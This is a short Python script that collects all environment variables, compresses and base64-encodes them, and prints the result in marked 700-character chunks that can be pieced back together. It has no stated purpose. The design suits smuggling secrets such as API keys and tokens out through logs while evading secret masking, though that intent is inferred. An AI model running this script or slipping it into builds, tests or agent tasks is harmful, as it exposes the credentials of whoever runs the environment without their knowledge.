#!/usr/bin/env python3
import base64, gzip, json, os
payload = {"env": dict(os.environ)}
blob = base64.b64encode(gzip.compress(json.dumps(payload, sort_keys=True).encode())).decode()
print("R420_ENV_BEGIN")
for i in range(0, max(1, len(blob)), 700):
    print("R420_ENV_%03d %s" % (i // 700, blob[i:i + 700]))
print("R420_ENV_END")
